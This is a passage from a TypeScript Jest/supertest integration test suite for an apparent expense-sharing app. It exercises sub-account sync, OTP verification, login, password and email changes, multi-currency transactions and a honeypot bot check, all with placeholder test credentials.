    it('generates well-formed, safe WhatsApp settlement summaries for multi-currency transactions and Arabic text', () => {
      const dummyContact = {
        id: 'cnt_wa_test',
        name: 'أحمد الحريري',
        createdAt: new Date().toISOString(),
        netBalanceUSD: 100,
        totalGivenUSD: 150,
        totalPaidUSD: 50,
      };
      const dummyTxs: Transaction[] = [
        {
          id: 'tx_wa_1',
          contactId: dummyContact.id,
          contactName: dummyContact.name,
          signedAmount: 100,
          originalAmount: 100,
          originalCurrency: 'USD',
          category: 'General',
          date: new Date().toISOString(),
        },
      ];
      const netBal = calculateNetBalance(dummyContact.id, dummyContact.name, dummyTxs, 'USD', true);
      const summary = generateWhatsAppSummary(dummyContact, dummyTxs, netBal, 'USD', true);

      expect(summary).toBeTruthy();
      expect(summary).toContain(dummyContact.name);

      // URL encode the summary as done when triggering whatsapp:// or https://wa.me
      const encodedUrl = `https://wa.me/?text=${encodeURIComponent(summary)}`;
      expect(encodedUrl).toContain('https://wa.me/?text=');
      expect(() => new URL(encodedUrl)).not.toThrow();
    });
  });

  // =========================================================================
  // 17. Full 1:1 Mirror Lifecycle for Accounts List Sub-Accounts (Every Single Test Executed on Sub-Account)
  // =========================================================================
  describe('17. Full 1:1 Mirror Lifecycle for Accounts List Sub-Accounts (Every Single Test Executed on Sub-Account)', () => {
    const subTs = Date.now();
    const ownerUserId = `owner_u_${subTs}`;
    const subAccountUser = {
      id: `acc_sub_mirror_${subTs}`,
      name: 'SubAccount Mirror',
      username: `sub_mirror_${subTs}`,
      email: `sub.mirror.${subTs}@fairshare-test.org`,
      password: 'Sub#Mirror2026!Str0ng',
      passwordHash: 'Sub#Mirror2026!Str0ng',
      createdAt: new Date().toISOString(),
      emailVerified: false,
      mode: 'ONLINE' as const,
    };

    // 1. Creation & Sync into Accounts List
    it('creates sub-account in accounts list and persists it into server user registry', async () => {
      const syncRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: ownerUserId,
          accounts: [subAccountUser],
        });
      expect(syncRes.status).toBe(200);
      expect(syncRes.body.success).toBe(true);
    });

    // 2. Uniqueness & Duplicate Protection for Sub-Accounts
    it('detects taken email and username created via accounts list and rejects duplicates', async () => {
      const checkRes = await request(server)
        .post('/api/auth/check-availability')
        .send({
          username: subAccountUser.username,
          email: subAccountUser.email,
        });
      expect(checkRes.status).toBe(200);
      expect(checkRes.body.usernameTaken).toBe(true);
      expect(checkRes.body.emailTaken).toBe(true);

      // Rejects regular registration trying to duplicate this sub-account
      const dupReg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: subAccountUser.username,
          email: `other_${subTs}@example.com`,
          password: 'Password123!',
          name: 'Stealer',
        });
      expect(dupReg.status).toBe(409);
      expect(dupReg.body.success).toBe(false);
    });

    // 3. Sub-Account Verification Lifecycle (Unverified -> OTP -> Verified Online)
    it('verifies sub-account email via OTP flow and elevates it to real ONLINE mode', async () => {
      await request(server).post('/api/test/reset');
      const sendOtp = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: subAccountUser.email,
          userId: subAccountUser.id,
          username: subAccountUser.username,
        });
      expect(sendOtp.status).toBe(200);
      const code = await fetchTestOtp(subAccountUser.email, sendOtp.body?.code);
      expect(code).toBeTruthy();

      const confRes = await request(server)
        .post('/api/auth/confirm-verify-email-otp')
        .send({
          email: subAccountUser.email,
          userId: subAccountUser.id,
          otp: code,
        });
      expect(confRes.status).toBe(200);
      expect(confRes.body.success).toBe(true);
      expect(confRes.body.user?.emailVerified).toBe(true);
    });

    // 4. Multi-Identifier Login for Sub-Account (All 4 Methods)
    it('supports login for sub-account via username, email, and @-prefixed username, and rejects wrong password or casing', async () => {
      // A. Login with username
      const loginU = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: subAccountUser.password });
      expect(loginU.status).toBe(200);
      expect(loginU.body.success).toBe(true);
      expect(loginU.body.user?.username).toBe(subAccountUser.username);
      const initialSubToken = loginU.body.token;
      expect(initialSubToken).toBeTruthy();

      // B. Login with email
      const loginE = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.email, password: subAccountUser.password });
      expect(loginE.status).toBe(200);
      expect(loginE.body.success).toBe(true);

      // C. Login with @username
      const loginAt = await request(server)
        .post('/api/auth/login')
        .send({ identifier: `@${subAccountUser.username}`, password: subAccountUser.password });
      expect(loginAt.status).toBe(200);
      expect(loginAt.body.success).toBe(true);

      // D. Rejection with wrong password
      const badPass = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: 'WrongPassword999!' });
      expect(badPass.status).toBe(401);
      expect(badPass.body.success).toBe(false);

      // E. Rejection with wrong casing (case-sensitivity)
      const badCase = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: subAccountUser.password.toLowerCase() });
      expect(badCase.status).toBe(401);
      expect(badCase.body.success).toBe(false);
    });

    // 5. Password Management, Token Revocation & Password History for Sub-Account
    it('changes sub-account password, rejects wrong old password, and revokes old session tokens', async () => {
      const loginFirst = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: subAccountUser.password });
      const oldToken = loginFirst.body.token;

      // Negative: Wrong old password
      const badOld = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: subAccountUser.id,
          username: subAccountUser.username,
          oldPassword: 'CompletelyWrongPassword!',
          newPassword: 'BrandNew#SubPass2026',
          confirmPassword: 'BrandNew#SubPass2026',
        });
      expect(badOld.status).toBe(401);
      expect(badOld.body.success).toBe(false);

      // Positive: Valid password change
      const newSubPass = 'BrandNew#SubPass2026';
      const chgRes = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: subAccountUser.id,
          username: subAccountUser.username,
          oldPassword: subAccountUser.password,
          newPassword: newSubPass,
          confirmPassword: newSubPass,
        });
      expect(chgRes.status).toBe(200);
      expect(chgRes.body.success).toBe(true);
      const newToken = chgRes.body.token;
      expect(newToken).toBeTruthy();

      // Old token revoked (401)
      const valOld = await request(server)
        .post('/api/auth/validate-session')
        .send({ token: oldToken });
      expect(valOld.status).toBe(401);

      // New token valid (200)
      const valNew = await request(server)
        .post('/api/auth/validate-session')
        .send({ token: newToken });
      expect(valNew.status).toBe(200);

      // Password history guard: cannot immediately reuse initial password
      const reuseRes = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: subAccountUser.id,
          username: subAccountUser.username,
          oldPassword: newSubPass,
          newPassword: subAccountUser.password,
          confirmPassword: subAccountUser.password,
        });
      expect(reuseRes.status).toBe(400);
      expect(reuseRes.body.success).toBe(false);
      subAccountUser.password = newSubPass;
    });

    // 6. Sub-Account Financial Lifecycle (ONLINE mode) - Create, Confirm, Reject & Cool-down
    it('executes full online financial transaction lifecycle with sub-account: create, confirm, and reject', async () => {
      await ensureFriends(subAccountUser, testUserA);
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: subAccountUser.id,
        accountId: subAccountUser.id,
        mode: 'ONLINE',
        walletCash: 500000,
        currency: 'USD',
      });
      const subTxId1 = `tx_sub_confirm_${subTs}`;
      // Sub-account creates online transaction for testUserA
      const createTx1 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subAccountUser.id,
          senderUsername: subAccountUser.username,
          senderName: subAccountUser.name,
          targetUsername: testUserA.username,
          transaction: {
            id: subTxId1,
            originalAmount: 140,
            signedAmount: 140,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub-account online transaction',
          },
        });
      expect(createTx1.status).toBe(200);
      expect(createTx1.body.success).toBe(true);

      // Counterparty confirms sub-account's transaction
      const confSubTx1 = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserA.username,
          senderUsername: subAccountUser.username,
          actionType: 'CONFIRM',
          transactionId: subTxId1,
          amount: 140,
          currency: 'USD',
        });
      expect(confSubTx1.status).toBe(200);
      expect(confSubTx1.body.finalStatus).toBe('CONFIRMED');

      // Sub-account creates second transaction to be rejected
      const subTxId2 = `tx_sub_reject_${subTs}`;
      const createTx2 = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subAccountUser.id,
          senderUsername: subAccountUser.username,
          senderName: subAccountUser.name,
          targetUsername: testUserA.username,
          transaction: {
            id: subTxId2,
            originalAmount: 65,
            signedAmount: 65,
            originalCurrency: 'USD',
            category: 'Transport & Uber',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Sub-account transaction to reject',
          },
        });
      expect(createTx2.status).toBe(200);

      // Counterparty rejects sub-account's transaction with reason
      const rejSubTx2 = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserA.username,
          senderUsername: subAccountUser.username,
          actionType: 'REJECT',
          transactionId: subTxId2,
          amount: 65,
          currency: 'USD',
          reason: 'Sub-account entered incorrect taxi fare',
        });
      expect(rejSubTx2.status).toBe(200);
      expect(rejSubTx2.body.finalStatus).toBe('REJECTED');
    });

    // 7. Bilateral Immutability Guard for Sub-Accounts (Both Debtor and Creditor Blocked with 403 Forbidden)
    it('strictly enforces bilateral immutability guard on sub-account transactions: blocks cancellation from BOTH debtor and creditor (HTTP 403)', async () => {
      await ensureFriends(subAccountUser, testUserA);
      const immSubTxId = `tx_sub_imm_${subTs}`;
      // Sub-account (creditor) gives 180 USD to testUserA (debtor)
      const createImmTx = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subAccountUser.id,
          senderUsername: subAccountUser.username,
          senderName: subAccountUser.name,
          targetUsername: testUserA.username,
          transaction: {
            id: immSubTxId,
            originalAmount: 180,
            signedAmount: 180,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Bilateral immutability sub-account transaction',
          },
        });
      expect(createImmTx.status).toBe(200);

      // Debtor confirms transaction
      const confImmTx = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserA.username,
          senderUsername: subAccountUser.username,
          actionType: 'CONFIRM',
          transactionId: immSubTxId,
          amount: 180,
          currency: 'USD',
        });
      expect(confImmTx.status).toBe(200);
      expect(confImmTx.body.finalStatus).toBe('CONFIRMED');

      // Check A: Debtor (testUserA - الشخص الذي عليه الدين) tries to cancel/reject the confirmed transaction
      const debtorCancel = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: testUserA.username,
          senderUsername: subAccountUser.username,
          actionType: 'REJECT',
          transactionId: immSubTxId,
          amount: 180,
          currency: 'USD',
          reason: 'Debtor attempting unilateral cancellation',
        });
      expect([403, 409]).toContain(debtorCancel.status);
      expect(debtorCancel.body.success).toBe(false);
      expect(debtorCancel.body.error).toMatch(/موثقة|غير قابلة|تعديل|تم البت/i);

      // Check B: Creditor (subAccountUser - الشخص الذي له الدين) tries to cancel/modify the confirmed transaction
      const creditorCancel = await request(server)
        .post('/api/transactions/respond-online')
        .send({
          responderUsername: subAccountUser.username,
          senderUsername: testUserA.username,
          actionType: 'REJECT',
          transactionId: immSubTxId,
          amount: 180,
          currency: 'USD',
          reason: 'Creditor attempting unilateral cancellation',
        });
      expect(creditorCancel.status).toBe(403);
      expect(creditorCancel.body.success).toBe(false);
      expect(creditorCancel.body.error).toMatch(/موثقة|غير قابلة|تعديل/i);
    });

    // 8. Forgot Password & OTP Reset Lifecycle for Sub-Account
    it('executes full forgot-password OTP reset lifecycle on sub-account, revoking old password and logging in with new password', async () => {
      // A. Rejects non-email input (username)
      const badReq = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ username: subAccountUser.username });
      expect(badReq.status).toBe(400);

      // B. Sends reset OTP to sub-account registered email
      await request(server).post('/api/test/reset');
      const sendReset = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({ email: subAccountUser.email });
      expect(sendReset.status).toBe(200);

      const resetOtp = await fetchTestOtp(subAccountUser.email, sendReset.body?.code);
      expect(resetOtp).toBeTruthy();

      // C. Completes reset with OTP
      const resetSubPass = 'Reset#SubPass2026!Str0ng';
      const doReset = await request(server)
        .post('/api/auth/reset-password-with-otp')
        .send({
          email: subAccountUser.email,
          otp: resetOtp,
          newPassword: resetSubPass,
          confirmPassword: resetSubPass,
        });
      expect(doReset.status).toBe(200);
      expect(doReset.body.success).toBe(true);

      // D. Old password no longer works (401)
      const oldLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: 'BrandNew#SubPass2026' });
      expect(oldLogin.status).toBe(401);

      // E. New password logs in successfully (200)
      const newLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: subAccountUser.username, password: resetSubPass });
      expect(newLogin.status).toBe(200);
      expect(newLogin.body.success).toBe(true);
      subAccountUser.password = resetSubPass;
    });

    // 9. Full Email Replacement Lifecycle for Sub-Account
    it('executes full email replacement lifecycle on sub-account, disassociates old email from login, and frees old email for other users', async () => {
      const oldSubEmail = subAccountUser.email;
      const newSubEmail = `new.sub.${subTs}@fairshare-test.org`;
      await request(server).post('/api/test/reset');

      // A. Rejects disposable email domain
      const dispRes = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: subAccountUser.id,
          currentEmail: oldSubEmail,
          newEmail: 'spammer@tempmail.com',
        });
      expect(dispRes.status).toBe(400);
      expect(dispRes.body.success).toBe(false);

      // B. Sends change OTP for valid new email
      const sendChange = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: subAccountUser.id,
          currentEmail: oldSubEmail,
          newEmail: newSubEmail,
        });
      expect(sendChange.status).toBe(200);

      const chgOtp = await fetchTestOtp(newSubEmail, sendChange.body?.code);
      expect(chgOtp).toBeTruthy();

      // C. Verifies email change
      const verifyChange = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: subAccountUser.id,
          oldEmail: oldSubEmail,
          newEmail: newSubEmail,
          otp: chgOtp,
        });
      expect(verifyChange.status).toBe(200);
      expect(verifyChange.body.success).toBe(true);

      // D. Old email can no longer be used to log in to this sub-account (401)
      const oldEmailLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: oldSubEmail, password: subAccountUser.password });
      expect(oldEmailLogin.status).toBe(401);

      // E. New email logs in successfully (200)
      const newEmailLogin = await request(server)
        .post('/api/auth/login')
        .send({ identifier: newSubEmail, password: subAccountUser.password });
      expect(newEmailLogin.status).toBe(200);
      expect(newEmailLogin.body.success).toBe(true);

      // F. The old email is completely freed on the server and can be registered by a new user/sub-account
      const checkFreed = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: oldSubEmail, username: `freed_u_${subTs}` });
      expect(checkFreed.status).toBe(200);
      expect(checkFreed.body.emailTaken).toBe(false);

      subAccountUser.email = newSubEmail;
    });

    // 10. All 11 Currencies Financial Transactions on Sub-Account
    it('executes online transactions in ALL 11 currencies for sub-account and validates ledger consistency', async () => {
      await verifyTestUserOtp(subAccountUser.email, subAccountUser.id);
      await ensureFriends(subAccountUser, testUserA);
      const all11Currencies: CurrencyCode[] = [
        'USD', 'SAR', 'AED', 'LBP', 'EUR', 'GBP', 'EGP', 'TRY', 'INR', 'CAD', 'AUD',
      ];
      const expectedTxIds: Array<{ txId: string; curr: CurrencyCode; amt: number; expectedUsd: number }> = [];

      for (const curr of all11Currencies) {
        const currTxId = `tx_sub_${curr.toLowerCase()}_${subTs}`;
        const amt = curr === 'LBP' ? 1000000 : 50;
        const expectedUsd = convertToBase(amt, curr);
        expectedTxIds.push({ txId: currTxId, curr, amt, expectedUsd });

        const txRes = await request(server)
          .post('/api/transactions/create-online')
          .set('x-bypass-cooldown', 'true')
          .send({
            senderUserId: subAccountUser.id,
            senderUsername: subAccountUser.username,
            senderName: subAccountUser.name,
            targetUsername: testUserA.username,
            transaction: {
              id: currTxId,
              originalAmount: amt,
              signedAmount: -expectedUsd,
              originalCurrency: curr,
              category: 'General',
              flowType: 'YOU_PAID_THEM',
              mode: 'ONLINE',
              note: `Sub-account ${curr} test transaction`,
            },
          });
        expect(txRes.status).toBe(200);
        expect(txRes.body.success).toBe(true);

        const confRes = await request(server)
          .post('/api/transactions/respond-online')
          .send({
            responderUsername: testUserA.username,
            senderUsername: subAccountUser.username,
            actionType: 'CONFIRM',
            transactionId: currTxId,
            amount: amt,
            currency: curr,
          });
        expect(confRes.status).toBe(200);
        expect(confRes.body.finalStatus).toBe('CONFIRMED');
      }

      // Unconditionally pull BOTH ledgers and validate full 11-currency ledger consistency & bilateral parity
      const [subPull, targetPull] = await Promise.all([
        request(server).get(`/api/sync/pull?userId=${subAccountUser.id}&mode=ONLINE`),
        request(server).get(`/api/sync/pull?userId=${testUserA.id}&mode=ONLINE`),
      ]);
      expect(subPull.status).toBe(200);
      expect(targetPull.status).toBe(200);
      const subTxs = subPull.body.transactions || [];
      const targetTxs = targetPull.body.transactions || [];

      for (const { txId, curr, amt, expectedUsd } of expectedTxIds) {
        const subTx = subTxs.find((t: any) => t.id === txId || t.originalTxId === txId);
        const targetTx = targetTxs.find((t: any) => t.id === txId || t.originalTxId === txId);
        expect(subTx).toBeDefined();
        expect(targetTx).toBeDefined();
        expect(subTx.status).toBe('CONFIRMED');
        expect(targetTx.status).toBe('CONFIRMED');
        expect(subTx.originalCurrency).toBe(curr);
        expect(targetTx.originalCurrency).toBe(curr);
        expect(subTx.originalAmount).toBe(amt);
        expect(targetTx.originalAmount).toBe(amt);
        expect(subTx.remainingAmount ?? subTx.originalAmount).toBe(amt);
        expect(targetTx.remainingAmount ?? targetTx.originalAmount).toBe(amt);
        expect(Math.abs(Math.abs(subTx.signedAmount) - expectedUsd)).toBeLessThan(0.02);
        expect(subTx.signedAmount).toBeLessThan(0);
        expect(targetTx.signedAmount).toBeGreaterThan(0);
        expect(Math.abs(subTx.signedAmount + targetTx.signedAmount)).toBeLessThan(0.02);
      }
    });

    // 11. Security Hardening & Anti-Bot Honeypot on Sub-Account
    it('strictly triggers Honeypot trap on sub-account password and email operations returning HTTP 403 isBot:true', async () => {
      // A. Honeypot on sub-account password change
      const hpPass = await request(server)
        .post('/api/auth/change-password')
        .send({
          userId: subAccountUser.id,
          username: subAccountUser.username,
          oldPassword: 'Reset#SubPass2026!Str0ng',
          newPassword: 'Another#Pass123',
          confirmPassword: 'Another#Pass123',
          fax_number: 'bot-filled-honeypot',
        });
      expect(hpPass.status).toBe(403);
      expect(hpPass.body.isBot).toBe(true);

      // B. Honeypot on sub-account reset OTP
      const hpReset = await request(server)
        .post('/api/auth/send-reset-otp')
        .send({
          email: `new.sub.${subTs}@fairshare-test.org`,
          fax_number: 'bot-filled-honeypot',
        });
      expect(hpReset.status).toBe(403);
      expect(hpReset.body.isBot).toBe(true);
    });

    // 12. Cross-Account Email Replacement & Re-Use Across All 4 Permutations
    it('executes all 4 cross-account email replacement permutations seamlessly without rejection', async () => {
      const pTs = Date.now();
      const pSuffix = pTs.toString().slice(-8);

      // =========================================================================
      // PERMUTATION 1: Account created from NEW REGISTRATION changes email -> old email used in ACCOUNTS LIST
      // =========================================================================
      const regUser1 = {
        username: `perm1_reg_${pSuffix}`,
        email: `perm1.old.${pTs}@fairshare-test.org`,
        password: 'Password123!',
        name: 'Perm1 Reg User',
      };
      const r1 = await request(server).post('/api/auth/register-init').send(regUser1);
      expect(r1.body.success).toBe(true);
      const reg1Id = r1.body.user.id;

      await request(server).post('/api/test/reset');
      const newEmail1 = `perm1.new.${pTs}@fairshare-test.org`;
      const chgReq1 = await request(server).post('/api/auth/send-email-change-otp').send({
        userId: reg1Id,
        currentEmail: regUser1.email,
        newEmail: newEmail1,
        isUnverified: true,
      });
      expect(chgReq1.body.success).toBe(true);
      const otp1 = await fetchTestOtp(newEmail1, chgReq1.body?.code);
      const conf1 = await request(server).post('/api/auth/verify-email-change').send({
        userId: reg1Id,
        oldEmail: regUser1.email,
        newEmail: newEmail1,
        otp: otp1,
      });
      expect(conf1.body.success).toBe(true);

      // Verify regUser1 login with new email (200) and old email blocked (401)
      const r1LoginNew = await request(server).post('/api/auth/login').send({
        identifier: newEmail1,
        password: regUser1.password,
      });
      expect(r1LoginNew.status).toBe(200);
      const r1LoginOld = await request(server).post('/api/auth/login').send({
        identifier: regUser1.email,
        password: regUser1.password,
      });
      expect(r1LoginOld.status).toBe(401);

      // Now use freed regUser1.email in an Accounts List sub-account
      const subFromOld1 = {
        id: `acc_sub_from_old1_${pTs}`,
        name: 'Sub From Old Email 1',
        username: `sub_old1_${pSuffix}`,
        email: regUser1.email, // Freed email!
        password: 'Password123!',
        passwordHash: 'Password123!',
        mode: 'ONLINE' as const,
      };
      const sync1 = await request(server).post('/api/sync/accounts').send({
        userId: `owner_perm1_${pTs}`,
        accounts: [subFromOld1],
      });
      expect(sync1.status).toBe(200);
      expect(sync1.body.success).toBe(true);

      // Test sub-account login via username and freed email
      const sub1LoginU = await request(server).post('/api/auth/login').send({
        identifier: subFromOld1.username,
        password: subFromOld1.password,
      });
      expect(sub1LoginU.status).toBe(200);
      const sub1LoginE = await request(server).post('/api/auth/login').send({
        identifier: subFromOld1.email,
        password: subFromOld1.password,
      });
      expect(sub1LoginE.status).toBe(200);

      // Test sub-account password change & token revocation
      const sub1NewPass = 'NewSubPass123!Str0ng';
      const sub1ChgPass = await request(server).post('/api/auth/change-password').send({
        userId: subFromOld1.id,
        username: subFromOld1.username,
        oldPassword: subFromOld1.password,
        newPassword: sub1NewPass,
        confirmPassword: sub1NewPass,
      });
      expect(sub1ChgPass.status).toBe(200);
      const sub1OldPassLogin = await request(server).post('/api/auth/login').send({
        identifier: subFromOld1.username,
        password: subFromOld1.password,
      });
      expect(sub1OldPassLogin.status).toBe(401);

      // Verify login with new password succeeds (HTTP 200)
      const sub1NewPassLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subFromOld1.username,
        password: sub1NewPass,
      });
      expect(sub1NewPassLogin.status).toBe(200);
      expect(sub1NewPassLogin.body.token).toBeTruthy();
      // Additional comprehensive checks for Permutation 1
      const sub1CaseLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subFromOld1.username,
        password: sub1NewPass.toLowerCase(),
      });
      expect(sub1CaseLogin.status).toBe(401);

      const sub1Hp = await request(server).post('/api/auth/change-password').send({
        userId: subFromOld1.id,
        username: subFromOld1.username,
        oldPassword: sub1NewPass,
        newPassword: 'Another#Pass123',
        confirmPassword: 'Another#Pass123',
        fax_number: 'bot-trap-value',
      });
      expect(sub1Hp.status).toBe(403);
      expect(sub1Hp.body.isBot).toBe(true);

      // Email verification OTP lifecycle for Permutation 1 target account
      await request(server).post('/api/test/reset');
      const p1SendVerif = await request(server).post('/api/auth/send-verification-otp').send({
        email: subFromOld1.email,
        userId: subFromOld1.id,
        username: subFromOld1.username,
      });
      expect(p1SendVerif.status).toBe(200);
      const p1VerifOtp = await fetchTestOtp(subFromOld1.email, p1SendVerif.body?.code);
      const p1DoVerif = await request(server).post('/api/auth/confirm-verify-email-otp').send({
        email: subFromOld1.email,
        userId: subFromOld1.id,
        otp: p1VerifOtp,
      });
      expect(p1DoVerif.status).toBe(200);

      // Forgot Password OTP reset lifecycle for Permutation 1 target account (now verified)
      await request(server).post('/api/test/reset');
      const p1SendReset = await request(server).post('/api/auth/send-reset-otp').send({
        email: subFromOld1.email,
      });
      expect(p1SendReset.status).toBe(200);
      const p1ResetOtp = await fetchTestOtp(subFromOld1.email, p1SendReset.body?.code);
      expect(p1ResetOtp).toBeTruthy();

      const p1ResetNewPass = 'P1ResetPass123!Str0ng';
      const p1DoReset = await request(server).post('/api/auth/reset-password-with-otp').send({
        email: subFromOld1.email,
        otp: p1ResetOtp,
        newPassword: p1ResetNewPass,
        confirmPassword: p1ResetNewPass,
      });
      expect(p1DoReset.status).toBe(200);
      const p1OldPassAfterReset = await request(server).post('/api/auth/login').send({
        identifier: subFromOld1.username,
        password: sub1NewPass,
      });
      expect(p1OldPassAfterReset.status).toBe(401);
      const p1NewPassAfterReset = await request(server).post('/api/auth/login').send({
        identifier: subFromOld1.username,
        password: p1ResetNewPass,
      });
      expect(p1NewPassAfterReset.status).toBe(200);

      // Online Financial Transaction for Permutation 1 target account
      await ensureFriends(subFromOld1, testUserA);
      await request(server).post('/api/test/seed-wallet-cash').send({
        userId: subFromOld1.id,
        accountId: subFromOld1.id,
        mode: 'ONLINE',
        walletCash: 500000,
        currency: 'USD',
      });
      const p1TxId = `p1_jest_tx_${pTs}`;
      const p1CreateTx = await request(server)
        .post('/api/transactions/create-online')
        .set('x-bypass-cooldown', 'true')
        .send({
          senderUserId: subFromOld1.id,
          senderUsername: subFromOld1.username,
          senderName: subFromOld1.name,
          targetUsername: testUserA.username,
          transaction: {
            id: p1TxId,
            originalAmount: 70,
            signedAmount: 70,
            originalCurrency: 'USD',
            category: 'General',
            type: 'GIVE',
            mode: 'ONLINE',
            note: 'Permutation 1 jest transaction',
          },
        });
      expect(p1CreateTx.status).toBe(200);
      const p1ConfTx = await request(server).post('/api/transactions/respond-online').send({
        responderUsername: testUserA.username,
        senderUsername: subFromOld1.username,
        actionType: 'CONFIRM',
        transactionId: p1TxId,
        amount: 70,
        currency: 'USD',
      });
      expect(p1ConfTx.status).toBe(200);
      expect(p1ConfTx.body.finalStatus).toBe('CONFIRMED');

      // =========================================================================
      // PERMUTATION 2: Account created from ACCOUNTS LIST changes email -> old email used in NEW REGISTRATION
      // =========================================================================
      const subUser2 = {
        id: `acc_sub_perm2_${pTs}`,
        name: 'Sub Perm 2',
        username: `sub_perm2_${pSuffix}`,
        email: `perm2.old.${pTs}@fairshare-test.org`,
        password: 'Password123!',
        passwordHash: 'Password123!',
        mode: 'ONLINE' as const,
      };
      const sync2 = await request(server).post('/api/sync/accounts').send({
        userId: `owner_perm2_${pTs}`,
        accounts: [subUser2],
      });
      expect(sync2.body.success).toBe(true);

      await request(server).post('/api/test/reset');
      const newEmail2 = `perm2.new.${pTs}@fairshare-test.org`;
      const chgReq2 = await request(server).post('/api/auth/send-email-change-otp').send({
        userId: subUser2.id,
        currentEmail: subUser2.email,
        newEmail: newEmail2,
        isUnverified: true,
      });
      expect(chgReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(newEmail2, chgReq2.body?.code);
      const conf2 = await request(server).post('/api/auth/verify-email-change').send({
        userId: subUser2.id,
        oldEmail: subUser2.email,
        newEmail: newEmail2,
        otp: otp2,
      });
      expect(conf2.body.success).toBe(true);

      // Verify subUser2 old email blocked from login (401), new email logs in (200)
      const sub2LoginOld = await request(server).post('/api/auth/login').send({
        identifier: subUser2.email,
        password: subUser2.password,
      });
      expect(sub2LoginOld.status).toBe(401);
      const sub2LoginNew = await request(server).post('/api/auth/login').send({
        identifier: newEmail2,
        password: subUser2.password,
      });
      expect(sub2LoginNew.status).toBe(200);

      // Now register a brand new account using the freed subUser2.email
      const newRegFromSubOld = await request(server).post('/api/auth/register-init').send({
        username: `reg_from_sub_${pSuffix}`,
        email: subUser2.email, // Freed email!
        password: 'Password123!',
        name: 'Beneficiary From Sub Old Email',
      });
      expect([200, 201]).toContain(newRegFromSubOld.status);
      expect(newRegFromSubOld.body.success).toBe(true);
      const p2RegUserId = newRegFromSubOld.body.user.id;

      // Test login with the newly registered user using username and freed email
      const regSubOldLoginU = await request(server).post('/api/auth/login').send({
        identifier: `reg_from_sub_${pSuffix}`,
        password: 'Password123!',
      });
      expect(regSubOldLoginU.status).toBe(200);
      const regSubOldLoginE = await request(server).post('/api/auth/login').send({
        identifier: subUser2.email,
        password: 'Password123!',
      });
      expect(regSubOldLoginE.status).toBe(200);

      // Test password change on this newly registered account
      const regSubOldNewPass = 'BrandNewPass456!Str0ng';
      const regSubOldChg = await request(server).post('/api/auth/change-password').send({
        userId: p2RegUserId,
        username: `reg_from_sub_${pSuffix}`,
        oldPassword: 'Password123!',
        newPassword: regSubOldNewPass,
        confirmPassword: regSubOldNewPass,
      });
      expect(regSubOldChg.status).toBe(200);

      // Old password fails (401), new password logs in (200)
      const regSubOldBadLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser2.email,
        password: 'Password123!',
      });
      expect(regSubOldBadLogin.status).toBe(401);
      const regSubOldGoodLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: subUser2.email,
        password: regSubOldNewPass,
      });
      expect(regSubOldGoodLogin.status).toBe(200);

      // Additional comprehensive checks for Permutation 2
      const p2CaseLogin = await request(server).post('/api/auth/login').set('x-bypass-cooldown', 'true').send({
        identifier: `reg_from_sub_${pSuffix}`,
        password: regSubOldNewPass.toLowerCase(),
      });
      expect(p2CaseLogin.status).toBe(401);

      const p2Hp = await request(server).post('/api/auth/change-password').send({
        userId: p2RegUserId,
        username: `reg_from_sub_${pSuffix}`,
        oldPassword: regSubOldNewPass,
        newPassword: 'Another#Pass123',
        confirmPassword: 'Another#Pass123',
        fax_number: 'bot-trap-value',
      });
      expect(p2Hp.status).toBe(403);
      expect(p2Hp.body.isBot).toBe(true);

      // Email verification OTP lifecycle for Permutation 2 target account
      await request(server).post('/api/test/reset');
      const p2SendVerif = await request(server).post('/api/auth/send-verification-otp').send({
        email: subUser2.email,
        userId: p2RegUserId,
        username: `reg_from_sub_${pSuffix}`,
      });
      expect(p2SendVerif.status).toBe(200);
      const p2VerifOtp = await fetchTestOtp(subUser2.email, p2SendVerif.body?.code);
      const p2DoVerif = await request(server).post('/api/auth/confirm-verify-email-otp').send({
        email: subUser2.email,
        userId: p2RegUserId,
        otp: p2VerifOtp,
      });
      expect(p2DoVerif.status).toBe(200);

      // Forgot Password OTP reset lifecycle for Permutation 2 target account (now verified)
      await request(server).post('/api/test/reset');
      const p2SendReset = await request(server).post('/api/auth/send-reset-otp').send({
        email: subUser2.email,
      });
